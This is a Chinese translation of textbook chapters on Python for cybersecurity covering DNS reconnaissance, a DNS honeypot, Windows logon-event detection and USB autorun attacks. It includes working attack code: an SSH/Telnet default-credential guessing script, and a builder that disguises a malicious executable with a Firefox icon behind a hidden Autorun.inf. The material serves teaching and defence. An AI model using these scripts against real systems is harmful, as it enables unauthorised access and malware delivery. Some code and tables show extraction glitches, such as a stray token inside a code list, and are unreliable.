代码文件 `DNSExploration.py` 演示了使用 DNS 进行侦察的方法。通过对域上的常见主机进行 DNS 查询，它可以识别目标组织基础设施中某些主机的用途。

#### 搜索 DNS 记录

DNS 查找请求 DNS 服务器提供与特定域名关联的 IP 地址。为了决定查询哪些域名，DNSExplorer 将常见主机列表（列在 `dns_search.txt` 中）与基础域名（示例中为 `google.com`）组合。表 1.1 显示了默认使用的主机列表。

**表 1.1：** DNSExplorer 默认主机

| | | | |
|---|---|---|---|
| www | secure | email | mail |
| vpn | cloud | remote | dns |
| owa | blog | ftp | admin |
| webmail | test | cdn | server |
| portal | api | ns | host |
| exchange | smtp | support | mysql |
| pop | dev | wiki | imap |
| web | cpanel | admin | mx |

读取要搜索的主机列表后，DNSExplorer 的主函数调用 `SubdomainSearch`。该函数遍历每个主机，并使用 `DNSRequest` 函数对每个主机执行 DNS 查找。

如果某些组织有多个特定类型的服务器，它们可能会对这些常见主机使用轻微变体。例如，拥有多个 DNS 服务器的组织可能会将它们命名为 `ns1.example.com`、`ns2.example.com` 等。

如果 `nums` 的值为 `True`，`HostSearch` 函数将可选地将数字 `0`–`10` 附加到主机上，以识别这些条目。

#### 执行 DNS 查找

DNSExplorer 使用 `dns.resolver.Resolver` 类的 `resolve` 函数来执行 DNS 查找。这在 `DNSRequest` 函数中通过命令 `result = res.resolve(domain)` 展示。该命令将返回与该子域名关联的 IP 地址集合，或者如果该子域名的记录不存在，则返回 `None`。

DNS 查询的结果存储在一个字典中，该字典存储键值对集合。这个名为 `domains` 的字典将特定主机（键）映射到与其关联的 IP 地址（值）。完成后，对每个发现的 IP 地址调用 `ReverseDNS` 函数，以查找还有哪些其他域名与它们关联。

#### 反向 DNS 查找

正向 DNS 查找将域名转换为 IP 地址，而反向 DNS 查找则从 IP 地址查找与其关联的域名。要执行反向 DNS 查找，`ReverseDNS` 函数使用 Python `socket` 库中的 `gethostbyaddr` 函数。

该函数返回 IP 地址的主机名以及与其关联的别名列表（即替代主机名）。`ReverseDNS` 函数将这些结果组合成与请求的 IP 地址关联的单一域名列表。

`ReverseDNS` 返回到 `DNSRequest` 后，新域名及其关联的 IP 地址被添加到 `domains` 字典中。其中一些域名已经知道（因为我们是从一个域名开始的）。

其他域名可能是新发现的，因为单台计算机可以有多个功能和多个关联的域名。如果反向 DNS 查找发现了新域名，则 `DNSRequest` 函数会递归调用自身并传入新域名。

### 运行代码

DNSExploration 可以在没有参数的情况下运行。这样做会产生以下示例输出（已截断）：

```
>python DNSExploration.py

www.google.com: ['172.217.13.68']

iad23s60-in-f4.1e100.net: ['172.217.13.68']

mail.google.com: ['142.251.33.197']
```


 
 ```
iad23s96- in- f5.1e100.net: ['142.251.33.197']

blog.google.com: ['172.217.7.233']

iad23s58- in- f9.1e100.net: ['172.217.7.233']

ns.google.com: ['216.239.32.10']

ns1.google.com: ['216.239.32.10']

smtp.google.com: ['209.85.232.26', '209.85.232.27', '209.85.201.26',

'209.85.201.27', '209.85.144.26']

...
```

在示例输出中，我们看到 `DNSExploration` 成功识别出多个活动的 Google 主机名，包括 `www`、`mail`、`blog`、`ns` 和 `smtp`。对主机名潜在变体的枚举还在 `ns1.google.com` 中找到了匹配项。

结果中还包含来自 `1e100.net` 域的多个不同命中，展示了代码发现唯一相关域的能力。Google 使用此域为其所有服务器分配域名，并在多项服务（搜索、Gmail 等）中保持一致。该域名源于 `1e100` 等于一古戈尔（googol），这正是公司名称的来源。

## 防御者的 DNS 探测

在上一节中，我们了解了攻击者如何利用组织的 DNS 基础设施进行侦察。公开可见的 DNS 条目提供了关于不同计算机用途及其托管服务的线索。

解决这个问题的一个方法是不要在 DNS 条目中放置潜在的敏感信息，只公开你希望对外可见的系统。

另一个选择是通过 DNS 主动进行欺骗。

以下代码清单中的 `HoneyResolver.py` 文件（以及本章的下载文件中可用）采用了第二种方法。`HoneyResolver` 的目标是充当一个 DNS 服务器，为真实的子域提供正确的响应，但将其他子域的查询指向蜜罐。

### HoneyResolver.py

```python
from dnslib import *
from dnslib.server import DNSServer

host="localhost"
port = 8053

subdomains = {
    "www.": "10.0.0.1",
    "smtp.": "10.0.0.2"
}

domain = "example.com"
honeyip = "10.0.0.0"
blocked = {}

class HoneyResolver:
    def resolve(self,request,handler):
        subdomain = str(request.q.qname.stripSuffix(domain+"."))
        if subdomain in subdomains:
            reply = request.reply()
            ip = subdomains[subdomain]
            reply.add_answer(RR(
                rname=request.q.qname,
                rtype=QTYPE.A,
                rclass=1,
                ttl=300,
                rdata=A
(ip)))
        else:
            reply = request.reply()
            reply.add_answer(RR(
                rname=request.q.qname,
                rtype=QTYPE.A,
                rclass=1,
                ttl=300,
                rdata=A(honeyip)))
        return reply

resolver = HoneyResolver()
server = DNSServer(resolver,port=port,address=host)
server.start_thread()

while True:
    time.sleep(5)
    server.stop()
```

`HoneyResolver` 使用 Python 的 `dnslib` 实现了一个简单的 DNS 服务器。`dnslib` 包含一个 `DNSServer` 类，它接收一个 `Resolver` 类，并将任何 DNS 请求发送给该 `Resolver` 进行处理。

创建服务器后，可以通过调用 `start_thread` 启动它，并将一直运行直到调用 `stop`。在本例中，循环（其循环条件为 `True`）使服务器持续运行，直到用户终止它。

### 处理 DNS 请求

`HoneyResolver` 类处理对 DNS 服务器的所有查询。`dnslib` 中对 `Resolver` 的唯一要求是它必须包含一个 `resolve` 函数。

全局变量 `subdomains` 为域 `example.com` 定义了几个有效的子域。`www.example.com` 的流量应路由到 IP 地址 `10.0.0.1`，对 `smtp.example.com` 的请求应发送到 `10.0.0.2`。任何其他子域的请求应发送到蜜罐的 IP 地址 `10.0.0.0`。

要确定请求是否针对有效子域，`HoneyResolver` 需要查找请求的域。该值存储在 `request.q.qname` 中，其类型为 `DNSLabel`。对于 `www.` 子域的请求，该值将保存为 `www.example.com.`（注意末尾的句点）。

`DNSLabel` 中的 `stripSuffix` 函数允许我们从子域末尾移除 `example.com.`。这将 `www.example.com.` 转换为 `www.`，即存储在 `subdomains` 中的值。使用 `in` 将结果与字典 `subdomains` 的键进行比较，以确定请求是否针对有效子域。

### 构建 DNS 响应

对有效子域请求的响应与指向蜜罐的响应之间的唯一区别是返回给客户端的 IP 地址。对于有效域的请求，可以在 `subdomains` 中查找此 IP 地址。

对于蜜罐域，所有请求使用相同的 IP 地址。

```python
reply = request.reply()
ip = subdomains[subdomain]
reply.add_answer(RR(
    rname=request.q.qname,
    rtype=QTYPE.A,
    rclass=1,
    ttl=300,
    rdata=A(ip)))
```

前面的代码片段展示了构建对有效子域请求回复的过程。`Resolver` 接收到的请求是一个 `DNSRecord` 实例。`DNSRecord` 类包含一个 `reply` 函数，用于构建响应框架。

有了这个框架，我们只需要添加客户端正在寻找的答案。`add_answer` 函数接收一个 `RR` 类的实例作为输入。

在此 `RR` 实例中，我们定义以下内容：

- `rname`：请求的子域名称。
- `rtype`：正在发送的 DNS 记录类型。在本例中，我们只发送 A 记录。
- `rclass`：值为 1 表示此响应属于 Internet 命名空间。
- `ttl`：TTL 定义响应应缓存多长时间。300 秒即五分钟。
- `rdata`：包含请求的 IP 地址。在本例中，它包装在 A 记录中。

响应构建完成后，将其返回给服务器，服务器再将其发送给客户端。

### 运行代码

在前面的示例中，我们使用 Google DNS 服务器进行查找。现在，我们需要配置 `DNSExploration` 以使用 `HoneyResolver` 作为其 DNS 服务器。

```python
res.nameservers = ["127.0.0.1"]
res.port = 8053
domain = "example.com"
nums = False
```

前面的代码片段展示了假设两个脚本在同一台机器上运行时，对 `DNSExploration` 代码的必要修改。

DNS 解析器使用的名称服务器应设置为环回地址（`127.0.0.1`），端口应更改为 `HoneyResolver` 使用的端口（`8053`）。此外，域应设置为 `example.com`，`nums` 应设置为 `False` 以禁用子域搜索。

完成这些更改后，启动 `HoneyResolver`，然后在本机的另一个终端中执行 `DNSExploration`。这应该会产生以下结果：

```
>python DNSExploration.py
www.example.com: ['10.0.0.1']
mail.example.com: ['10.0.0.0']
remote.example.com: ['10.0.0.0']
blog.example.com: ['10.0.0.0']
webmail.example.com: ['10.0.0.0']
server.example.com: ['10.0.0.0']
ns.example.com: ['10.0.0.0']
smtp.example.com: ['10.0.0.2']
pop.example.com: ['10.0.0.0']
imap.example.com: ['10.0.0.0']
admin.example.com: ['10.0.0.0']
secure.example.com: ['10.0.0.0']
...
```

`HoneyResolver` 配置为将 `www.` 和 `smtp.` 子域分别解析到 `10.0.0.1` 和 `10.0.0.2`。如前所述，所有其他子域应重定向到 `10.0.0.0` 的蜜罐。

## 总结

MITRE ATT&CK 框架的 Pre-ATT&CK 部分描述了攻击者在网络攻击生命周期的准备阶段可以采取的行动。这包括侦察和资源开发。


 
本章深入探讨了侦察战术中的主动扫描和搜索开放技术数据库技术。主动扫描的代码示例展示了一个端口扫描器以及用于对抗它的代码，而搜索开放技术数据库的代码则利用 DNS 基础设施进行侦察和欺骗。

## 建议练习

1. `PortScan.py`中的`SYNScan`函数目前仅根据是否返回 SYN/ACK 数据包来检查端口是否开放。修改代码以区分关闭的端口（返回 RST）和被防火墙过滤的端口（不返回任何内容）。

2. 目前，`PortScan.py`实现了 SYN 和 DNS 扫描。修改它以包含其他类型的扫描，例如 ACK 和 XMAS 扫描。

3. 修改`DNSExploration.py`，按 IP 地址而非域名对结果进行分组。这有助于识别组织内具有多种功能的系统。

4. 目前`HoneyResolver.py`很容易区分真实和虚假结果，因为所有虚假结果都解析到同一个 IP 地址。修改代码，使某些虚假子域名仅解析到各自分配的唯一 IP 地址。

5. `HoneyResolver.py`仅发送包含 A 记录的响应，这对于某些请求来说是不合适的。扩展代码，为每个请求发送正确类型的记录。

---

# 第二章

## 获取初始访问权限

在第一章"实现 Pre-ATT&CK 目标"中，我们讨论了攻击者如何进行侦察并开发执行攻击所需的资源。*在规划攻击并将这些资源部署到位后，下一步合乎逻辑的步骤就是尝试获取对目标环境的访问权限。*

这一目标在 MITRE ATT&CK 框架的初始访问战术中有所描述。如图 2.1 所示，该战术包含九种技术，详细说明了攻击者实现初始访问的各种方式。

**图 2.1：** MITRE ATT&CK：初始访问

在本章中，我们将重点关注其中的两种技术：有效账户和通过可移动介质复制。Python 示例代码将演示如何使用 Python 来设置或执行这些攻击，以及防御者如何使用 Python 来防御它们。

本章的代码示例存档可在[`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity)找到，包含以下示例代码文件：

- `TestDefaultCredentials.py`
- `ValidAccountDetection.py`
- `AutorunSetup.py`
- `AutorunDetection.py`

### 有效账户

初始访问战术中的有效账户技术利用了这样一个事实：用户和机器账户必须存在于目标系统上。如果攻击者能够猜测或以其他方式获取这些账户的凭据，他们就可以通过以合法用户身份进行身份验证来轻松访问系统。

在本节中，我们假设攻击者知道目标系统上的一组默认账户。这是一个合理的假设，因为大多数操作系统或设备制造商都会在其系统上包含某些账户。例如，Windows 机器很可能有一个`Administrator`账户，Linux 包含一个`root`账户，而物联网（IoT）设备制造商可能会在其设备上嵌入供应商特定的账户。

如果用户没有或无法禁用或更改这些账户的密码，简单的 Google 搜索就可以揭示设备的默认凭据，从而允许访问这些设备。这种攻击技术正是 Mirai 僵尸网络及其许多变种能够访问数万个易受攻击设备的原因。

#### 发现默认账户

对有效和默认账户的测试最好通过网络进行。

几种不同的协议允许远程访问计算机，包括 RDP、SSH 和 Telnet。FTP、SMTP 和许多网站需要用户身份验证才能访问受保护的功能。利用这些系统的身份验证门户，攻击者可以测试一组凭据对特定设备是否有效。

##### `TestDefaultCredentials.py`

```python
import paramiko
import telnetlib
import socket

def SSHLogin(host,port,username,password):
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(host,port=port,username=username,password=password)
        ssh_session = ssh.get_transport().open_session()
        if ssh_session.active:
            print("SSH login successful on %s:%s with username %s and password %s" % (host,port,username,password))
            ssh.close()
    except:
        print("SSH login failed %s %s" % (username,password))

def TelnetLogin(host,port,username,password):
    tn = telnetlib.Telnet(host,port,timeout=1)
    tn.readUntil(b"login: ")
    tn.write((username + "\n").encode("utf-8"))
    tn.readUntil(b"Password: ")
    tn.write((password + "\n").encode("utf-8"))
    try:
        result = tn.expect([b"Last login"])
        if (result[0] > 0):
            print("Telnet login successful on %s:%s with username %s and password %s" % (host,port,username,password))
            tn.close()
    except (EOFError,socket.timeout):
        print("Telnet login failed %s %s" % (username,password))

host = "127.0.0.1"
sshport = 2200
telnetport = 23

with open("defaults.txt","r") as f:
    for line in f:
        vals = line.split()
        username = vals[0].strip()
        password = vals[1].strip()
        SSHLogin(host,sshport,username,password)
        TelnetLogin(host,telnetport,username,password)
```

代码示例`TestDefaultCredentials.py`演示了攻击者如何使用远程访问协议来测试潜在的账户凭据。此代码示例尝试使用 SSH 和 Telnet 协议对目标系统进行身份验证。

##### 访问默认凭据列表

`TestDefaultCredentials`的目标是确定目标系统上的账户是否使用了常见的凭据。我们测试的凭据对是从 Python 代码主部分中名为`defaults.txt`的文件读取的，如下面的代码片段所示：

```python
with open("defaults.txt","r") as f:
    for line in f:
        vals = line.split()
        username = vals[0].strip()
        password = vals[1].strip()
```

在此片段中，我们通过调用`open()`函数以只读方式打开`defaults.txt`，并将此句柄命名为`f`。这使我们能够在`for`循环中遍历文件的每一行。

此文件中的凭据格式为`"username password"`。`for`循环内对`split()`的调用使用空格作为分隔符将用户名和密码分开。结果存储在`username`和`password`变量中，此前调用`strip()`以去除任何不必要的空白字符。

##### 在 Python 中启动 SSH 连接

SSH 代表**S**ecure **Sh**ell，是一种加密客户端和服务器之间所有通信的协议。用户可以使用用户名和密码或服务器信任的 RSA 密钥对向 SSH 服务器进行身份验证。

在此示例中，我们将使用`paramiko`库来处理 SSH 连接的机制。`SSHLogin`函数中对`paramiko.SSHClient()`的调用设置了一个 SSH 客户端实例。下一行说明，如果服务器的公钥不受我们计算机信任，则应自动将其添加到受信任密钥列表中。

接下来，在我们的`SSHClient`实例中调用`connect`函数，使我们能够测试一组潜在的凭据。创建会话（称为`ssh_session`）后，我们可以测试是否猜对了正确的凭据组。


 
运行此函数时，我们可能会遇到三种情况之一。如果凭据正确，我们应该能成功登录。如果不正确，登录将失败。然而，也有可能发生错误导致测试无效（例如网络连接中断）。

前两种情况通过检查 SSH 会话的 `active` 变量的值来处理。如果会话处于活动状态，说明我们识别出了正确的凭据，并相应地打印结果。如果会话未激活，则凭据不正确，不打印任何内容。

`except` 块处理最后一种情况，即发生错误且测试无效。在这种情况下，代码会打印该组用户名和密码的登录尝试失败。这使得我们可以对该组凭据进行后续测试，以尝试确定它们是否有效。

![图 6](img/index-45_1.png)

#### 在 Python 中执行 Telnet 查询

SSH 协议旨在替代不安全的 Telnet 协议。两者功能相同，但 SSH 提供比 Telnet 更强的身份验证和数据保护。然而，尽管存在安全问题，Telnet 仍被某些系统使用，例如物联网设备。

图 2.2 展示了 Wireshark 中 Telnet 认证流的片段。

虽然某些数据包的内容无法打印，但认证信息清晰可见。Telnet 协议使用 `login:` 提示输入用户名，然后使用 `Password:` 请求密码。

**图 2.2：** Telnet 认证示例

这些提示使得使用 Python 的 `telnetlib` 库实现 Telnet 客户端变得容易。在设置好 `Telnet` 客户端实例后，我们可以使用 `read_until()` 函数读取服务器发送的数据，直到收到特定响应。在第一个提示（`login:`）处，我们提供用户名；在第二个提示（`Password:`）处，我们输入密码。

此时，我们可能拥有一个有效的 Telnet 会话，但需要进行验证。为此，我们可以利用 Telnet 服务器的另一个常见特性。如图 2.2 所示，许多服务器会显示上次成功登录的时间，前提是之前发生过 Telnet 登录。`expect` 函数允许我们消耗来自服务器的数据，直到看到短语 `Last login`。`expect` 函数返回该短语在服务器发送数据中的索引，因此非负结果意味着我们找到了它。如果是这样，我们打印成功消息。否则，凭据不正确，连接将在一秒后超时，并打印失败消息。

与 SSH 客户端一样，也有可能出现问题。

例如，我们可能正在尝试连接到一个使用 `user:` 而不是 `login:` 来提示用户名的 Telnet 服务器。如果是这种情况，我们对 `read_until()` 的调用将永远不会触发。

如果是这种情况，我们将读取服务器发送的数据末尾并继续寻找更多数据，从而触发超时或文件结束（EOF）异常。在这种情况下，`TelnetLogin` 函数将打印一个类似于 `SSHLogin` 的错误，表明需要进一步测试。

### 运行代码

`TestDefaultCredentials` 旨在确定 SSH 或 Telnet 服务器是否允许使用一组默认凭据进行身份验证。要使代码成功运行，需要运行这些服务器。在 Linux 系统上最容易实现，可以通过包管理器安装和启用 SSH 和 Telnet。

在运行具有 `defaults.txt` 中凭据的用户账户的系统上运行 SSH 和 Telnet 服务器时，运行 `TestDefaultCredentials` 会产生类似以下的输出：

```
>python TestDefaultCredentials.py

SSH login successful on 127.0.0.1:22 with username user1 and password Password!123

Telnet login successful on 127.0.0.1:23 with username user1 and password Password!123
```

如图所示，代码将打印出任何产生成功登录的凭据。在这种情况下，凭据 `user1` 和 `Password!123` 被 SSH 和 Telnet 服务器同时接受。

### 防御者的账户监控

前面的示例演示了如何使用 Python 测试远程登录服务中默认凭据或其他受损凭据的使用情况。

在本节中，我们探讨防御者如何使用 Python 检测 Windows 登录尝试。

#### ValidAccountDetection.py

```python
import win32evtlog

server = "localhost"

logtype = "Security"

flags = win32evtlog.EVENTLOG_FORWARDS_READ|\
win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID):
    logs = []
    h = win32evtlog.OpenEventLog(server,logtype)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
                else:
                    break
    return logs

def DetectBruteForce():
    failures = {}
    events = QueryEventLog(4625)
    for event in events:
        if event.StringInserts[0].startswith("S-1-5-21"):
            account = event.StringInserts[1]
            if account in failures:
                failures[account] += 1
            else:
                failures[account] = 1
    for account in failures:
        print("%s: %s failed logins" % (account,failures[account]))

def CheckDefaultAccounts():
    with open("defaults.txt","r") as f:
        defaults = [[x for x in line.split(' ')][0] for line in f]
    with open("allowlist.txt","r") as f:
        allowed = f.read().splitlines()
    events = QueryEventLog(4624)
    for event in events:
        if event.StringInserts[8] == ["10","3"]:
            if event.StringInserts[5] in defaults:
                if event.StringInserts[18] not in allowed:
                    print("Unauthorized login to %s from %s" %
                    (event.StringInserts[5],event.StringInserts[18]))

DetectBruteForce()
CheckDefaultAccounts()
```

代码示例 `ValidAccountDetection.py` 使用 Windows 事件日志检测对特定账户的登录失败尝试。在凭据填充攻击中，攻击者尝试许多不同的凭据对，这些失败的登录将会很常见。

该代码还使用事件日志来检测对默认账户或其他受控访问账户的未授权访问。例如，某个特定账户可能只能从特定 IP 地址或一组 IP 地址合法访问，任何其他登录尝试都会自动引起怀疑。

#### Windows 事件日志简介

Windows 在多个不同的日志文件中记录各种事件。在本示例中，我们将重点关注安全日志。可以使用 Windows 操作系统自带的**事件查看器**访问此日志。

![图 7](img/index-48_1.png)

Windows 为每种事件类型分配代码，可以使用这些代码搜索和过滤事件日志。对于本练习，我们主要关注两个事件代码：

- **4624：** 成功的登录尝试
- **4625：** 失败的登录尝试

图 2.3 展示了成功登录尝试（代码 4624）的 Windows 事件日志示例。如图所示，此日志条目包含有关该事件的大量信息，包括目标用户名（`Administrator`）、域名等。

**图 2.3：** Windows 事件日志示例

对于此事件，一个值得关注的字段是 `LogonType`。Windows 为各种类型的登录事件分配不同的代码。表 2.1 列出了登录类型及其含义。

**表 2.1：** Windows 登录类型

| 登录类型 | 登录标题 | 描述 |
|----------|----------|------|
| 0 | System | 仅由系统账户使用，例如系统启动时。 |
| 2 | Interactive | 用户登录到此计算机。 |
| 3 | Network | 用户或计算机从网络登录到此计算机。 |
| 4 | Batch | 批处理登录类型由批处理服务器使用，其中进程可能代表用户执行而无需其直接干预。 |
| 5 | Service | 服务由服务 |


 
 控制管理器。

7

解锁

此工作站已解锁。

8

NetworkCleartext

用户从网络登录到此计算机。用户的密码以其未哈希的形式传递给了身份验证包。内置的身份验证包在通过网络发送凭据之前都会对其进行哈希处理。凭据不会以明文形式（也称为`cleartext`）通过网络传输。

9

NewCredentials

调用方克隆了其当前令牌，并为出站连接指定了新凭据。新的登录会话具有相同的本地标识，但对其他网络连接使用不同的凭据。

10

RemoteInteractive

用户通过终端服务或远程桌面远程登录到此计算机。

11

CachedInteractive

用户使用本地存储在网络计算机上的凭据登录到此计算机。域控制器未被联系以验证凭据。

12

CachedRemoteInteractive

与 RemoteInteractive 相同。这用于内部审计。

13

CachedUnlock

工作站登录。

## 第 2 章 ■ 获取初始访问权限

在本练习中，我们主要关注登录类型 10 `RemoteInteractive`和登录类型 3 `Network`。这表明有人使用 RDP 或类似方法远程向目标设备进行身份验证。

RDP 是凭据填充攻击和横向移动的常用工具，因为它暴露了身份验证门户，并在成功身份验证后提供对目标系统的深度访问。在查找对特殊账户的无效访问时，我们将筛选这些登录类型。

#### 在 Python 中访问事件日志

`pywin32` Python 模块中的`win32evtlog`库使得在 Python 中访问和查看事件日志成为可能。`QueryEventLog`函数使用此库从安全日志中提取事件数据，供程序中的其他函数进行分析。

要成功查询 Windows 事件日志，我们需要了解一些关键信息，包括以下内容：

- **服务器：** Windows 允许本地或远程访问事件日志。在这种情况下，我们将使用`localhost`作为`server`值来查询本地日志。
- **日志类型：** Windows 有几个不同的日志文件。要监控身份验证数据，我们需要安全日志。
- **标志：** 标志定义了我们希望如何读取日志数据。使用`EVENTLOG_FORWARDS_READ`和`EVENTLOG_SEQUENTIAL_READ`。

有了这些信息，我们可以调用`OpenEventLog()`并开始读取其内容。对`ReadEventLog()`的调用被放置在无限循环中，因为我们一次只能读取几条记录。当没有剩余条目时（导致`events`为`False`），循环终止。

`QueryEventLog`的目标是筛选和提取具有特定事件 ID 的条目。`DetectBruteForce`将使用事件 ID `4625`来查找失败的登录尝试，而`CheckDefaultAccounts`则搜索事件 ID 为`4624`的成功登录。

#### 检测失败的登录尝试

对`QueryEventLog`的调用为`DetectBruteForce`提供了一系列代表失败登录尝试的日志条目。下一阶段是确定这些尝试表明的是凭据填充尝试，还是用户输入密码时的打字错误。

为此，`DetectBruteForce`统计每个用户账户的失败登录尝试次数。此过程的第一步是识别哪些登录尝试是针对用户账户的，哪些不是。

图 2.4 显示了失败登录尝试的示例日志。`EventData`字段中的值在 Python 中称为`StringInserts`。

**图 2.4：** 失败登录尝试

我们需要确定登录尝试是针对哪个用户账户的。此值存储在`TargetUserName`中，这是第六个`EventData`字段或`StringInserts[5]`。代码使用以用户名索引的 Python 字典来存储失败登录的计数。如果事件记录是某个账户失败登录的首次实例，则创建新的字典条目。否则，相应字典条目中的值递增。

在函数末尾，打印每个用户的失败登录尝试次数。根据此值，管理员可以确定对给定账户的失败登录尝试是否表明存在攻击，还是可以归因于简单的错误。

#### 识别对默认账户的未授权访问

除了检测试图进行的凭据填充攻击外，`Valid-looking`还查找对某些账户的未授权访问。

访问尝试的有效性基于 IP 地址允许列表来确定。

在加载默认账户列表和允许列表，并查询事件 ID 为`4624`的事件日志后，`CheckDefaultAccounts`对这些日志条目执行一系列检查，包括以下内容：

- **`StringInserts[8]`：** 此值存储登录类型值。检查值为`3`和`10`的情况，以查找"网络"或"远程交互"会话，例如通过 RDP 的登录尝试。
- **`StringInserts[5]`：** 此值存储用户名。代码检查此用户名是否在默认/受限账户列表中。
- **`StringInserts[18]`：** 此值存储登录尝试来源的 IP 地址。如果此值不在允许列表中，则该登录尝试是未授权的。

如果特定日志条目通过了这三项检查，则表明对受保护账户的未授权登录。在这种情况下，代码会向用户报告这一事实。

### 运行代码

既然我们已经了解了`ValidAccountDetection`的功能，运行它以产生类似于以下的输出。由于访问 Windows 事件日志需要相应的权限，此代码必须在管理员命令提示符中运行。

```
>python ValidAccountDetection.py

-: 3 failed logins
testuser: 2 failed logins
Unauthorized login to Administrator from 97.126.53.119
```

上述输出展示了`ValidAccountDetection`的两个功能。前几行显示了系统上某些账户的失败登录尝试。这里的低数字意味着计算机不太可能遭受凭据填充攻击。

输出的最后一行列出了对计算机的未授权访问尝试。在这种情况下，我们看到有人从允许列表中未包含的 IP 地址访问了 Administrator 账户。这表明需要进一步调查，并为受影响的系统实施更好的访问控制。

### 通过可移动媒体进行复制

利用有效用户账户使攻击者能够通过网络访问目标系统。虽然这种攻击向量有效且被广泛使用，但它也可能被基于网络的安全解决方案检测和阻止。

获取初始访问权限的另一种方法是使用可移动媒体，如 USB 驱动器、CD/DVD 等。当用户将可移动媒体插入驱动器时，媒体上的恶意内容可能会在其计算机上运行。

#### 利用自动运行

过去，Windows 操作系统默认启用自动运行。这使得分发在这些设备上的软件更加用户友好，因为当驱动器插入计算机时，主应用程序会自动运行。

然而，同样的功能也可能被滥用来通过可移动媒体分发恶意软件。因此，Windows 操作系统默认禁用自动运行。

自动运行对于运行旧版操作系统或用户决定启用自动运行的计算机来说是可行的感染向量。在自动运行被禁用的情况下，一个足够诱人的文件名可能会诱使用户自行执行恶意软件。

##### AutorunSetup.py

```python
import PyInstaller.__main__
import shutil
import os

filename = "malicious.py"
exename = "benign.exe"
icon = "Firefox.ico"
pwd = "X:"
```


 
 ```python
usbdir = os.path.join(pwd,"USB")
```

*续*

**32**

**第 2 章** ■ **获取初始访问权限**

*(续)*

```python
if os.path.isfile(exename):
    os.remove(exename)
```

#### 从 Python 脚本创建可执行文件

```python
PyInstaller.__main__.run([
    "malicious.py",
    "--onefile",
    "--clean",
   CTF  "--log-level=ERROR",
    "--name="+exename,
    "--icon="+icon
])
```

#### 清理 PyInstaller 残留

```python
shutil.move(os.path.join(pwd,"dist",exename),pwd)
shutil.rmtree("dist")
shutil.rmtree("build")
shutil.rmtree("__pycache__")
os.remove(exename+".spec")
```

#### 创建自动运行文件

```python
with open("Autorun.inf","w") as o:
    o.write("(Autorun)\n")
    o.write("Open="+exename+"\n")
    o.write("Action=Start Firefox Portable\n")
    o.write("Label=My USB\n")
    o.write("Icon="+exename+"\n")
```

#### 将文件移至 USB 并设置为隐藏

```python
shutil.move(exename,usbdir)
shutil.move("Autorun.inf",usbdir)
os.system("attrib +h \""+os.path.join(usbdir,"Autorun.inf")+"\"")
```

示例代码 `AutorunSetup.py` 使用 Python 从 Python 脚本创建一个恶意可执行文件，并为其生成一个自动运行文件。随后这些文件会被移动到指定的 USB 目录中。

##### 将 Python 脚本转换为 Windows 可执行文件

Python 是一种解释型语言，这意味着 Python 代码需要解释器才能执行。虽然 Python 是一种常用语言，但 Windows 默认并不附带 Python，因此我们不能假设目标系统已经安装了它。

Python 的 `pyinstaller` 包解决了这个问题。它允许将 Python 脚本打包为 Windows 可移植可执行文件（PE 文件）。该文件包含代码及其所有必需库的副本，使其能够在任何 Windows 系统上运行。

`AutorunSetup` 使用 `pyinstaller` 将恶意 Python 脚本转换为可执行文件。这是通过调用 `PyInstaller.__main__.run` 并传入以下参数来实现的：

- `malicious.py`：这是要转换为可执行文件的 Python 源文件。
- `--onefile`：指定输出应为单个独立的可执行文件。
- `--clean`：在构建可执行文件之前，清除 `pyinstaller` 的缓存并删除临时文件。
- `--log-level=ERROR`：指定在 `pyinstaller` 运行期间，仅将错误级别的日志消息打印到终端。
- `--name=exename`：指定生成的可执行文件名称应设置为 `exename` 中的值（`benign.exe`）。
- `--icon=icon`：设置生成的可执行文件的显示图标（Mozilla Firefox 标志）。

运行此代码会生成一个独立的可执行文件，该文件运行关联 Python 文件中的代码。此可执行文件可用作自动运行脚本的目标，或用于社会工程学攻击。通过使可执行文件看起来像是可信的东西（如 Mozilla Firefox），攻击者可以增加用户点击并运行代码的可能性。

##### 生成自动运行文件

Windows 自动运行使用名为 `Autorun.inf` 的文件来定义自动运行程序应执行的操作。该文件具有类似于以下示例的固定格式：

```
(Autorun)
Open=benign.exe
Action=Start Firefox Portable
Label=My USB
Icon=benign.exe
```

上述文件指定了当 USB 驱动器插入计算机时应自动运行 `benign.exe`，并且自动播放对话框应显示"Start Firefox Portable"。在 Windows 资源管理器中，USB 驱动器应显示为"My USB"，并使用 `benign.exe` 中的图标，而非标准驱动器图标。

`AutorunSetup` 使用以下代码片段创建此 `Autorun.inf` 文件：

```python
with open("Autorun.inf","w") as o:
    o.write("(Autorun)\n")
    o.write("Open="+exename+"\n")
```

*续*

![Image 9](img/index-56_1.png)

**34**

**第 2 章** ■ **获取初始访问权限**

*(续)*

```python
    o.write("Action=Start Firefox Portable\n")
    o.write("Label=My USB\n")
    o.write("Icon="+exename+"\n")
```

此代码片段打开一个文件进行写入，并使用默认值和变量中包含的值逐行构建 `Autorun.inf` 文件。

##### 设置可移动媒体

创建 `Autorun.inf` 文件后，剩下的工作就是将其和生成的可执行文件放置到恶意可移动驱动器上。使用 `shutil.move`，代码将这些文件重新定位到 `usbdir` 中指定的驱动器位置。

程序还采取了一个额外步骤，使用命令 `os.system("attrib +h \""+os.path.join(usbdir,"Autorun.inf")+"\"")` 隐藏 `Autorun.inf` 文件。`os.system()` 函数允许在 Windows 命令提示符下执行代码。此代码使用 `attrib +h` 命令隐藏 `Autorun.inf` 文件。

隐藏 `Autorun.inf` 文件的原因是，已知自动运行存在安全风险，可能被滥用。如果某台计算机上禁用了自动运行，用户可能更倾向于点击恶意可执行文件，如果他们看不到旨在自动运行它的 `Autorun.inf` 文件的话。

### 运行代码

现在，尝试运行 `AutorunSetup.py`。执行时，请将 `usbdir` 更改为您系统上存在的目录。

如果成功，此命令将不会产生任何输出。但是，在 `usbdir` 指示的位置，您应该会看到类似于图 2.5 的内容。

**图 2.5：** USB 目录

此图显示了带有 Firefox 图标的可执行文件 `benign.exe`。此外，`Autorun.inf` 图标呈半透明状态，表明它是隐藏的，之所以可见只是因为 Windows 资源管理器设置为显示隐藏文件。

### 检测自动运行脚本

